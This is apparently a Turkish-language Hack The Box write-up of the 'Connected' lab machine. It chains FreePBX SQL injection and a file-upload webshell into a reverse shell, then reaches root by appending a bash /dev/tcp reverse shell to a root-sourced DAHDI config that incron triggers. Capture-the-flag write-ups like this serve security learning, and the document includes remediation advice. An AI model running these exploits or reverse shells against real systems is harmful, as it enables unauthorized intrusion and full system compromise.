
---
layout: default
title: "HTB - Connected"
permalink: /writeups/connected/
---

# Hack The Box - Connected

| Özellik | Detay |
| :--- | :--- |
| **Platform** | Hack The Box |
| **İşletim Sistemi** | Linux |
| **Zorluk** | Easy |
| **Durum** | Retired |
| **Hedef IP** | 10.129.245.100 |
| **Odak Noktası** | FreePBX, SQL Injection, RCE, Incron, Privilege Escalation |

---

## 1. Keşif ve Port Taraması (Reconnaissance)

İlk aşamada hedef makinenin açık portlarını ve çalışan servislerini belirlemek için Nmap taraması gerçekleştirdik.

```bash
nmap -sC -sV 10.129.245.100
```

Tarama sonucunda hedef üzerinde çalışan web servisini tespit ettik. Daha detaylı inceleme sonucunda web uygulamasının FreePBX kullandığını gördük.

Hedefin IP adresine eriştiğimizde web sunucusu bizi aşağıdaki domaine yönlendirdi:

```text
connected.htb
```

Bu nedenle domain adresini yerel hosts dosyamıza ekledik:

```bash
echo "10.129.245.100 connected.htb" | sudo tee -a /etc/hosts
```

Böylece uygulamaya IP adresi yerine domain üzerinden erişebilir hâle geldik.

## 2. Web Uygulaması İncelemesi (Enumeration)

Web uygulamasını incelediğimizde FreePBX kullandığını tespit ettik.

Sayfanın alt kısmında (footer) uygulamanın sürüm bilgisi yer alıyordu:

```text
FreePBX 16.0.40.7
```

Sürüm bilgisinin belirlenmesi, uygulamanın bilinen güvenlik açıklarını araştırabilmemiz açısından önemliydi.

Araştırmalarımız sonucunda FreePBX'i etkileyen iki güvenlik açığı üzerinde durduk:

- **CVE-2025-57819:** Kimlik doğrulaması gerektirmeyen SQL Injection.
- **CVE-2025-61678:** Dosya yükleme mekanizması üzerinden kod çalıştırılmasına imkân sağlayan güvenlik açığı.

Bu iki açığın birlikte kullanılması, hedef sistemde ilk erişimi elde etmemizi sağlayacaktı.

## 3. İlk Erişim (Initial Access)

### 3.1. SQL Injection — CVE-2025-57819

İlk güvenlik açığı, Endpoint Manager modülündeki SQL Injection zafiyetiydi.

Bu açık sayesinde kimlik doğrulaması olmadan FreePBX veritabanına müdahale edilebiliyordu.

Kullanılan exploit, veritabanına yeni bir yönetici hesabı ekleyerek yönetim paneline erişim sağladı.

### 3.2. Dosya Yükleme ve Uzaktan Kod Çalıştırma — CVE-2025-61678

İlk açıktan yararlanarak yönetim paneline erişim sağladıktan sonra ikinci güvenlik açığını kullandık.

Firmware yükleme mekanizmasındaki güvenlik açığı üzerinden web sunucusunun erişebildiği bir konuma PHP webshell yükledik. Bu sayede hedef sistem üzerinde komut çalıştırabilecek bir yol elde ettik.

Kullandığımız exploit:

```text
https://github.com/0xEhab/FreePBX-CVE-2025-57819-RCE
```

Öncelikle exploit dosyalarının bulunduğu dizine geçtik:

```bash
cd /home/kali/FreePBX-CVE-2025-57819-RCE/
```

Ardından VPN arayüzümüzün IP adresini kontrol ettik:

```bash
ip a show tun0
```

Kali makinemizin HTB VPN IP adresi:

```text
10.10.17.110
```

Reverse shell bağlantısını alabilmek için 4444 portunda Netcat dinleyicisi başlattık:

```bash
nc -lvnp 4444
```

Daha sonra exploit'i çalıştırdık:

```bash
python3 exploit.py --rhost connected.htb --rport 80 --http --lhost 10.10.17.110 --lport 4444
```

Exploit başarıyla çalıştı ve yönetici hesabı oluşturuldu. Ardından FreePBX yönetim paneline giriş yapıldı ve webshell yüklendi.

Önemli çıktı:

```text
[+] admin row inserted into ampusers
[+] authenticated as svc_ux9m4
[+] webshell live: http://connected.htb/<random-path>/<random-file>.php
[*] firing reverse shell -> 10.10.17.110:4444
[*] payload sent, check your listener
```

4444 portundaki dinleyicimize bağlantı geldi ve hedef sistem üzerinde shell elde ettik.

İlk olarak mevcut kullanıcıyı kontrol ettik:

```bash
whoami
```

Çıktı:

```text
asterisk
```

Kullanıcı ve grup bilgilerini kontrol ettiğimizde:

```bash
id
```

Aşağıdaki sonucu elde ettik:

```text
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

Böylece hedef sisteme `asterisk` kullanıcısı olarak erişim sağladık.

## 4. Kullanıcı Bayrağı (User Flag)

Hedef sistemde erişim sağladıktan sonra kullanıcı bayrağının bulunduğu dosyayı aradık.

```bash
find /home -name user.txt 2>/dev/null
```

Dosyanın konumunu tespit ettik:

```text
/home/asterisk/user.txt
```

Ardından dosyanın içeriğini görüntüledik:

```bash
cat /home/asterisk/user.txt
```

Böylece User Flag elde edildi.

## 5. Yetki Yükseltme (Privilege Escalation)

`asterisk` kullanıcısı olarak erişim sağladıktan sonra sistem üzerinde yetki yükseltme imkânlarını araştırmaya başladık.

### 5.1. Incrond Servisinin Tespit Edilmesi

Sistem üzerinde yaptığımız incelemelerde `incrond` servisinin çalıştığını fark ettik.

`cron` servisinden farklı olarak `incrond`, belirli zaman aralıklarına göre değil, dosya sistemi üzerinde gerçekleşen olaylara göre komut çalıştırır.

Çalışan süreçleri kontrol ettik:

```bash
ps aux | grep -i incron
```

Çıktıda aşağıdaki süreci gördük:

```text
root ... /usr/sbin/incrond
```

Burada dikkat çeken nokta, servisin root kullanıcısı tarafından çalıştırılmasıydı.

### 5.2. Incron Kurallarının İncelenmesi

Incron yapılandırma dosyalarını incelemek için aşağıdaki komutu kullandık:

```bash
cat /etc/incron.d/legacy
```

Çıktıda özellikle şu satır dikkat çekti:

```text
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

Bu kuralın anlamı, izlenen dosyaya yazma işlemi tamamlandığında `sysadmin_dahdi_restart` betiğinin çalıştırılmasıydı.

Dosyanın izinlerini kontrol ettik:

```bash
ls -l /var/spool/asterisk/sysadmin/dahdi_restart
```

Çıktı:

```text
-rw-rw-r-- 1 asterisk asterisk 0 ...
```

Dosyanın sahibi `asterisk` olduğu için mevcut kullanıcımız bu dosyaya yazabiliyordu.

Bu durum, root tarafından çalışan bir mekanizmayı tetikleyebilmemizi sağlıyordu.

### 5.3. Root Yetkisiyle Çalışan Betiğin İncelenmesi

Incron tarafından çalıştırılan betiği inceledik:

```bash
cat /usr/sbin/sysadmin_dahdi_restart
```

Betik içerisinde aşağıdaki komutlar bulunuyordu:

```bash
#!/bin/sh

/etc/init.d/asterisk stop

sleep 5

/etc/init.d/dahdi restart

sleep 5

export PATH=$PATH:/usr/local/sbin/:/usr/local/bin/
`which amportal` start
```

Bizim için önemli olan satır şuydu:

```bash
/etc/init.d/dahdi restart
```

Bu satır, DAHDI servisinin yeniden başlatıldığını gösteriyordu.

### 5.4. Yazılabilir Yapılandırma Dosyasının Bulunması

DAHDI servisinin hangi yapılandırma dosyasını kullandığını anlamak için servis betiğini inceledik:

```bash
grep -n 'init.conf' /etc/init.d/dahdi
```

Çıktıda şu satırı gördük:

```bash
[ -r /etc/dahdi/init.conf ] && . /etc/dahdi/init.conf
```

Buradaki `.` operatörü, yapılandırma dosyasının mevcut shell ortamında çalıştırılmasını sağlar.

Yani dosya yalnızca okunmuyor, içerisindeki shell komutları da çalıştırılıyordu.

Dosyanın izinlerini kontrol ettik:

```bash
ls -l /etc/dahdi/init.conf
```

Çıktı:

```text
-rw-r--r-- 1 asterisk asterisk 771 ...
```

Dosyanın sahibi `asterisk` olduğu için mevcut kullanıcımız bu dosyayı değiştirebiliyordu.

Böylece yetki yükseltme zincirini ortaya çıkardık:

```text
asterisk kullanıcısı
       |
       v
Yazılabilir init.conf
       |
       v
Root yetkisiyle çalışan incrond
       |
       v
Yazılabilir dahdi_restart dosyası
       |
       v
sysadmin_dahdi_restart betiği
       |
       v
DAHDI servisinin yeniden başlatılması
       |
       v
init.conf dosyasının yüklenmesi
       |
       v
Root yetkisiyle komut çalıştırılması
```

### 5.5. Incron Olayının Tetiklenmesi

Root yetkisiyle reverse shell bağlantısı alabilmek için Kali makinemizde 9001 portunu dinlemeye aldık:

```bash
nc -lvnp 9001
```

Daha sonra yapılandırma dosyasına reverse shell payload'ını ekledik:

```bash
echo 'bash -c "bash -i >& /dev/tcp/10.10.17.110/9001 0>&1" &' >> /etc/dahdi/init.conf
```

Son olarak incron tarafından izlenen dosyaya yazma işlemi gerçekleştirerek olayı tetikledik:

```bash
echo test >> /var/spool/asterisk/sysadmin/dahdi_restart
```

Bu işlem sonucunda incron kuralı devreye girdi ve root yetkisiyle çalışan yardımcı betik tetiklendi.

DAHDI servisi yeniden başlatılırken değiştirdiğimiz `init.conf` dosyası yüklendi ve reverse shell payload'ı çalıştırıldı.

Böylece root yetkisiyle yeni bir bağlantı elde ettik.

## 6. Root Erişimi (Root Flag)

Root shell elde ettikten sonra yetkimizi doğrulamak için aşağıdaki komutu kullandık:

```bash
id
```

Beklenen çıktı:

```text
uid=0(root) gid=0(root) groups=0(root)
```

Ardından root bayrağının bulunduğu dosyayı görüntüledik:

```bash
cat /root/root.txt
```

Böylece makine üzerinde root erişimi elde edilmiş oldu.

## 7. Saldırı Zinciri (Attack Chain)

| Aşama | Bulgu / Teknik |
| :--- | :--- |
| Keşif | Nmap port ve servis taraması |
| Web İncelemesi | FreePBX sürüm tespiti |
| Zafiyet Tespiti | CVE-2025-57819 SQL Injection |
| İlk Erişim | Yönetici hesabı oluşturulması |
| Uzaktan Kod Çalıştırma | CVE-2025-61678 File Upload / RCE |
| Shell Erişimi | Reverse Shell ile `asterisk` kullanıcısı |
| Yetki Yükseltme | Incron ve yazılabilir yapılandırma dosyaları |
| Root Erişimi | Root yetkisiyle komut çalıştırılması |

## 8. Güvenlik Önerileri ve Çözüm Yolları (Remediation)

### SQL Injection ve Kimlik Doğrulama Güvenliği

- SQL sorgularında parametreli sorgular (Prepared Statements) kullanılmalıdır.
- Kullanıcı girdileri güvenli şekilde doğrulanmalı ve sorgulara doğrudan eklenmemelidir.
- Yönetim hesaplarının oluşturulması ve değiştirilmesi yetkilendirme kontrolleriyle korunmalıdır.
- FreePBX ve ilgili modüller güncel güvenlik sürümlerinde tutulmalıdır.

### Dosya Yükleme Güvenliği

- Dosya yüklemelerinde uzantı kontrolünün yanında dosya içeriği de doğrulanmalıdır.
- Yüklenen dosyalar doğrudan çalıştırılabilir web dizinlerinde tutulmamalıdır.
- Web sunucusu kullanıcısının dosya sistemi üzerindeki yetkileri sınırlandırılmalıdır.
- Firmware yükleme işlemleri kimlik doğrulama ve yetkilendirme kontrolleriyle korunmalıdır.

### Linux Yetki ve Dosya İzinleri

- Root yetkisiyle çalışan servislerin kullandığı yapılandırma dosyaları normal kullanıcılar tarafından değiştirilememelidir.
- `/etc/dahdi/init.conf` gibi kritik dosyaların sahiplik ve izinleri düzenli olarak kontrol edilmelidir.
- Incron kuralları ve tetikledikleri betikler güvenli şekilde yapılandırılmalıdır.
- Ayrıcalıklı servisler yalnızca ihtiyaç duydukları minimum yetkilerle çalıştırılmalıdır.

### İzleme ve Güncelleme

- Yetkisiz dosya değişiklikleri izlenmeli ve loglanmalıdır.
- Şüpheli reverse shell bağlantıları ve beklenmeyen süreçler takip edilmelidir.
- FreePBX, modülleri ve işletim sistemi güvenlik güncellemeleri düzenli olarak uygulanmalıdır.

## 9. Öğrenilenler (Key Takeaways)

Connected makinesi boyunca birçok önemli güvenlik konusuyla karşılaştık:

- **Sürüm Tespiti:** FreePBX sürümünü belirleyerek bilinen güvenlik açıklarını araştırdık.
- **SQL Injection:** Kimlik doğrulaması olmadan veritabanına müdahale edilebildiğini gördük.
- **Zafiyet Zincirleme:** Birden fazla güvenlik açığını bir araya getirerek uzaktan kod çalıştırma elde ettik.
- **Reverse Shell:** Netcat kullanarak hedef sistemden kendi makinemize bağlantı aldık.
- **Linux Yetki Yükseltme:** Yanlış yapılandırılmış incron kurallarının nasıl yetki yükseltme imkânı oluşturabileceğini öğrendik.
- **Yazılabilir Yapılandırma Dosyaları:** Root yetkisiyle çalışan bir servis tarafından yüklenen yazılabilir yapılandırma dosyalarının ne kadar kritik olabileceğini gördük.

Bu makineden çıkardığımız en önemli ders, yetki yükseltmenin her zaman kernel açıkları üzerinden gerçekleşmediğidir. Yanlış yapılandırılmış otomasyon servisleri ve ayrıcalıklı süreçler tarafından yüklenen yazılabilir dosyalar da root erişimine giden bir yol oluşturabilir.

---

[← Ana Sayfaya Dön](https://husrevoz.github.io/)

